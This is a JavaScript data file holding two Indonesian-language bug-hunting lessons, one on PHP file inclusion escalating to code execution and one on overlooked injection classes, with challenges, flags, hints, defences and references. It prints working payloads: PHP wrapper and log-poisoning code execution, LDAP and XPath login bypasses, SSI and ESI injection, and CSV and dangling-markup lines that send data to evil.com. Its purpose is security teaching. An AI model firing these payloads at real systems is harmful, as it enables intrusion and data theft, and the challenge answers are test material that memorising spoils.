export const classics = [
  {
    id: 'file-inclusion',
    group: 'Kerentanan Web (OWASP)',
    icon: '📂',
    navTitle: 'File Inclusion (LFI/RFI)',
    title: 'File Inclusion (LFI/RFI) → RCE',
    subtitle: 'Path traversal hanya membaca file. File inclusion bisa menjalankan kode — ini escalation-nya.',
    level: 'mahir',
    blocks: [
      { type: 'p', text: 'Modul Path Traversal mengajarkan **membaca** file (`?file=../../etc/passwd`). File Inclusion satu langkah lebih jauh dan jauh lebih berbahaya: aplikasi **meng-`include`/mengeksekusi** file yang path-nya kamu kontrol. Kalau kamu bisa membuat konten yang kamu kendalikan di-`include`, kamu dapat **RCE**. Sangat umum di PHP (`include`, `require`).' },

      { type: 'h', text: 'LFI vs RFI' },
      { type: 'list', items: [
        '**LFI (Local File Inclusion)**: meng-include file yang sudah ada di server (`include($_GET["page"].".php")`). Escalation ke RCE lewat wrapper, log poisoning, atau file yang kamu kontrol.',
        '**RFI (Remote File Inclusion)**: meng-include URL eksternal (`include("http://attacker.com/shell.txt")`) — RCE langsung. Jarang (butuh `allow_url_include=On`) tapi mematikan.',
      ]},

      { type: 'h', text: 'PHP Wrappers — senjata utama LFI' },
      { type: 'p', text: 'PHP punya "wrapper" protokol yang mengubah LFI biasa menjadi pembaca source code atau eksekutor kode:' },
      { type: 'code', lang: 'text', code: `# 1) php://filter — baca SOURCE CODE (base64), bukan hasil eksekusi.
#    Membocorkan kredensial DB, kunci API di dalam .php.
?page=php://filter/convert.base64-encode/resource=config

# Filter chain modern -> RCE tanpa file (teknik "wrapwrap"):
?page=php://filter/convert.iconv.UTF8.CSISO2022KR|...|resource=/etc/passwd

# 2) data:// — sematkan kode PHP langsung (butuh allow_url_include):
?page=data://text/plain,<?php system($_GET['c']);?>&c=id

# 3) expect:// — eksekusi perintah langsung (jika ekstensi aktif):
?page=expect://id

# 4) phar:// — memicu deserialization objek -> gadget chain -> RCE.
?page=phar://uploaded.jpg/x` },
      { type: 'callout', variant: 'tip', text: '`php://filter/convert.base64-encode` adalah yang pertama dicoba: ia membocorkan source code file `.php` apa pun (yang biasanya tersembunyi karena dieksekusi). Dari source, kamu sering menemukan kredensial & jalur bug lain.' },

      { type: 'h', text: 'LFI → RCE tanpa wrapper (log & env poisoning)' },
      { type: 'p', text: 'Kalau wrapper diblok, kamu masih bisa RCE dengan **menanam kode PHP ke file yang bisa di-include**, lalu meng-include-nya:' },
      { type: 'list', items: [
        '**Log poisoning**: kirim request dengan `User-Agent: <?php system($_GET["c"]);?>`, lalu include `/var/log/apache2/access.log`. Kode di log dieksekusi.',
        '**/proc/self/environ**: include environment proses; racuni via `User-Agent`/`Referer`.',
        '**PHP session poisoning**: taruh payload di data session, include file `/var/lib/php/sessions/sess_<id>`.',
        '**Include file upload**: unggah "gambar" berisi PHP, lalu include path-nya lewat LFI.',
      ]},
      { type: 'callout', variant: 'danger', text: 'LFI→RCE memberi eksekusi kode penuh. Untuk PoC: jalankan `id`/`whoami` saja, atau baca satu file non-sensitif. Jangan tanam webshell persisten atau jalankan perintah destruktif — itu melewati batas riset.' },

      { type: 'h', text: 'Latihan — LFI menembus ke RCE' },
      { type: 'challenge', challenge: {
        kind: 'lfi',
        id: 'ch-lfi-1',
        diff: 'mahir',
        title: 'Dari include ke source & RCE',
        prompt: 'Aplikasi meng-include parameter page. Buktikan kamu bisa lebih dari sekadar membaca /etc/passwd.',
        hint: 'Baca source: php://filter/convert.base64-encode/resource=config · RCE: data://text/plain,<?php system("id")?> · atau /proc/self/environ',
        flag: 'BHA{lfi_to_rce_via_wrappers}',
        explain: 'Wrapper php://filter membocorkan source; data://, /proc/self/environ, log poisoning, dan phar:// mencapai eksekusi kode. Perbaikan: jangan pakai input user sebagai path include; allowlist halaman yang boleh, matikan allow_url_include.',
      }},

      { type: 'h', text: 'Pertahanan' },
      { type: 'list', items: [
        'Jangan pernah memakai input user untuk membangun path `include`/`require`.',
        'Allowlist eksplisit nama halaman yang valid (mapping, bukan konkatenasi path).',
        '`allow_url_include=Off` & `allow_url_fopen=Off` (matikan RFI/data://).',
        'Simpan file upload di luar webroot & non-eksekusi; validasi konten nyata.',
      ]},

      { type: 'h', text: 'Referensi' },
      { type: 'list', items: [
        '[OWASP — Testing for Local/Remote File Inclusion](https://owasp.org/www-project-web-security-testing-guide/)',
        '[HackTricks — LFI to RCE](https://book.hacktricks.wiki/en/pentesting-web/file-inclusion/)',
        '[php filter chain generator (synacktiv)](https://github.com/synacktiv/php_filter_chain_generator)',
      ]},
    ],
  },
  {
    id: 'classic-missed',
    group: 'Kerentanan Web (OWASP)',
    icon: '🧷',
    navTitle: 'Kelas Bug Klasik Terlewat',
    title: 'Kelas Bug Klasik yang Sering Terlewat',
    subtitle: 'Injeksi & teknik klasik yang jarang diuji hunter modern — tapi tetap dibayar.',
    level: 'mahir',
    blocks: [
      { type: 'p', text: 'Banyak hunter modern langsung fokus ke bug "keren" dan melewatkan kelas klasik yang masih hidup di aplikasi lama, enterprise, dan backend non-web. Menguasainya melengkapi cakupanmu jadi benar-benar menyeluruh.' },

      { type: 'h', text: 'LDAP Injection' },
      { type: 'p', text: 'Bila input masuk ke filter query LDAP (umum di login korporat/Active Directory) tanpa escaping, kamu bisa membelokkan struktur filter — sering berujung **auth bypass**.' },
      { type: 'code', lang: 'text', code: `# Filter server: (&(uid=USER)(userPassword=PASS))
# Suntik metakarakter LDAP: * ( ) & |
Username: *)(uid=*))(|(uid=*        Password: apa saja
Username: admin)(&)                 Password: apa saja
Username: admin                     Password: *   (wildcard cocok apa pun)

# Tujuan: buat filter selalu bernilai benar tanpa kredensial valid.` },
      { type: 'challenge', challenge: {
        kind: 'ldap',
        id: 'ch-ldap-1',
        diff: 'mahir',
        title: 'LDAP auth bypass',
        prompt: 'Bobol login LDAP dengan menyuntik metakarakter ke filter query.',
        hint: 'Coba username: *)(uid=*  atau  admin)(&)  — atau password: *',
        flag: 'BHA{ldap_injection_auth_bypass}',
        explain: 'Metakarakter `*`, `(`, `)`, `&`, `|` mengubah struktur filter LDAP menjadi selalu-cocok. Perbaikan: escape input LDAP (RFC 4515), pakai bind dengan kredensial ter-parameter.',
      }},

      { type: 'h', text: 'XPath Injection' },
      { type: 'p', text: 'Mirip SQLi tapi untuk data XML yang di-query dengan XPath. `\' or \'1\'=\'1` versi XPath membelokkan seleksi node — auth bypass & ekstraksi data XML.' },
      { type: 'code', lang: 'text', code: `# Query: //user[name/text()='USER' and password/text()='PASS']
Username: ' or '1'='1        Password: ' or '1'='1
Username: admin' or '1'='1' or 'a'='a

# Blind XPath: ekstraksi karakter demi karakter dengan substring()
' or substring(//user[1]/password,1,1)='a' or 'x'='y` },

      { type: 'h', text: 'SSI & ESI Injection' },
      { type: 'p', text: '**Server-Side Includes (SSI)**: bila server memproses direktif `<!--#... -->` pada halaman berisi input kita → eksekusi perintah. **Edge-Side Includes (ESI)**: direktif yang diproses oleh CDN/proxy (Varnish, Akamai) → SSRF, bypass, bahkan XSS lewat cache.' },
      { type: 'code', lang: 'text', code: `# SSI — jika input dipantulkan ke file .shtml yang diproses:
<!--#exec cmd="id"-->
<!--#include virtual="/etc/passwd"-->

# ESI — jika edge memproses tag ESI dari respons:
<esi:include src="http://169.254.169.254/latest/meta-data/"/>
<esi:include src="http://internal-only/"/>   # SSRF via edge` },

      { type: 'h', text: 'PHP Type Juggling & Magic Hashes' },
      { type: 'p', text: 'PHP membandingkan `==` secara **longgar**: `"0e123" == "0e456"` bernilai TRUE karena keduanya dianggap `0` (notasi ilmiah). Bila aplikasi membandingkan hash/token dengan `==`, "magic hash" (hash yang berbentuk `0e[angka]`) bisa **melewati verifikasi** tanpa tahu nilai aslinya.' },
      { type: 'code', lang: 'text', code: `# Perbandingan longgar yang rentan:
if ($_POST['token'] == $secret_token) { ... }   # == bukan ===

# "0e..." semua-angka dianggap 0 -> dua magic hash berbeda == TRUE.
# Contoh MD5 magic hash: md5('240610708') = 0e462097431906509019562988736854
# Catatan PHP 8: "1abc" == 1 kini FALSE (angka dibandingkan sebagai string).
# Tapi magic hash "0e[angka]" TETAP tembus di PHP 8 (keduanya numeric string).` },
      { type: 'challenge', challenge: {
        kind: 'typejuggle',
        id: 'ch-typejuggle-1',
        diff: 'mahir',
        title: 'Bypass token via type juggling',
        prompt: 'Verifikasi token pakai == longgar. Lolos tanpa tahu token asli.',
        hint: 'Kirim magic hash lain berbentuk 0e diikuti hanya angka, mis. 0e215962017',
        flag: 'BHA{php_type_juggling_magic_hash}',
        explain: 'PHP == menganggap dua string "0e[angka]" sama-sama 0. Perbaikan: pakai === (strict) dan hash_equals() untuk perbandingan konstan-waktu.',
      }},

      { type: 'h', text: 'CSV / Formula Injection' },
      { type: 'p', text: 'Bila aplikasi mengekspor data pengguna ke CSV/Excel, nilai yang diawali `=`, `+`, `-`, `@` ditafsirkan spreadsheet sebagai **formula** saat dibuka — bisa mengeksekusi perintah atau mengeksfiltrasi data di mesin korban (staff yang membuka export).' },
      { type: 'code', lang: 'text', code: `# Isi field (mis. nama/alamat) dengan formula:
=cmd|'/c calc'!A1                    # eksekusi (Excel + DDE)
=HYPERLINK("http://evil.com?"&A1)    # eksfiltrasi data sel
=1+1                                 # probe: jika jadi 2 di export -> rentan
@SUM(1+9)*cmd|...` },

      { type: 'h', text: 'Dangling Markup Injection' },
      { type: 'p', text: 'Saat kamu bisa menyuntik HTML tapi XSS diblok (CSP/filter), **dangling markup** mencuri data: buka sebuah atribut/tag tanpa menutupnya, sehingga HTML setelahnya (termasuk token CSRF) "tertelan" dan terkirim ke server-mu.' },
      { type: 'code', lang: 'html', code: `<!-- Suntikkan tag gambar dengan atribut yang tak ditutup -->
<img src='https://evil.com/leak?html=
<!-- Semua HTML sampai kutip berikutnya menjadi bagian URL -->
<!-- termasuk token tersembunyi: <input name=csrf value=SECRET> -->
<!-- -> terkirim ke evil.com tanpa JavaScript, menembus CSP script-src -->` },

      { type: 'h', text: 'Reverse Tabnabbing' },
      { type: 'p', text: 'Link `target="_blank"` tanpa `rel="noopener"` memberi halaman tujuan akses ke `window.opener` — halaman jahat bisa mengarahkan tab asal ke situs phishing.' },
      { type: 'callout', variant: 'warn', text: 'Catatan 2026: browser modern (Chrome 88+, Firefox 79+, Safari 12.1+) menerapkan `noopener` **otomatis** untuk `target="_blank"`, jadi `window.opener` umumnya sudah `null`. Ini sekarang mayoritas ber-severity **informational** — tetap relevan pada browser lama atau saat opener diset eksplisit via `window.open()` tanpa `noopener`.' },
      { type: 'code', lang: 'javascript', code: `// Di halaman yang dibuka lewat target=_blank tanpa noopener:
if (window.opener) window.opener.location = 'https://phishing-target.com';
// Tab lama korban diam-diam berubah jadi halaman login palsu.
// Perbaikan: rel="noopener noreferrer" pada semua link target=_blank.` },

      { type: 'h', text: 'Email / SMTP Header Injection' },
      { type: 'p', text: 'Varian CRLF: bila input (mis. nama/subject di form kontak) masuk ke header email tanpa filter, `\\r\\n` menyisipkan header tambahan — menambah `Bcc`/`Cc` untuk membajak pengiriman email atau spam atas nama server target.' },
      { type: 'code', lang: 'text', code: `# Field "nama" atau "subject":
Budi%0d%0aBcc:korban@mail.com%0d%0a
Budi%0d%0aContent-Type:text/html  # ubah body jadi HTML

# Server mengirim email ke penerima tambahan -> penyalahgunaan relay.` },

      { type: 'callout', variant: 'warn', text: 'Kelas bug ini sering "low/medium" sendirian, tapi jadi kuat saat di-chain (CSV injection ke staff internal, dangling markup mencuri CSRF token → CSRF, LDAP/XPath → auth bypass penuh). Selalu pikirkan chain-nya.' },

      { type: 'h', text: 'Referensi' },
      { type: 'list', items: [
        '[PortSwigger — Dangling markup injection](https://portswigger.net/web-security/cross-site-scripting/dangling-markup)',
        '[OWASP — LDAP / XPath / SSI Injection](https://owasp.org/www-community/attacks/)',
        '[OWASP — CSV Injection](https://owasp.org/www-community/attacks/CSV_Injection)',
        '[GoSecure — ESI Injection](https://www.gosecure.net/blog/2018/04/03/beyond-xss-edge-side-include-injection/)',
      ]},
    ],
  },
]
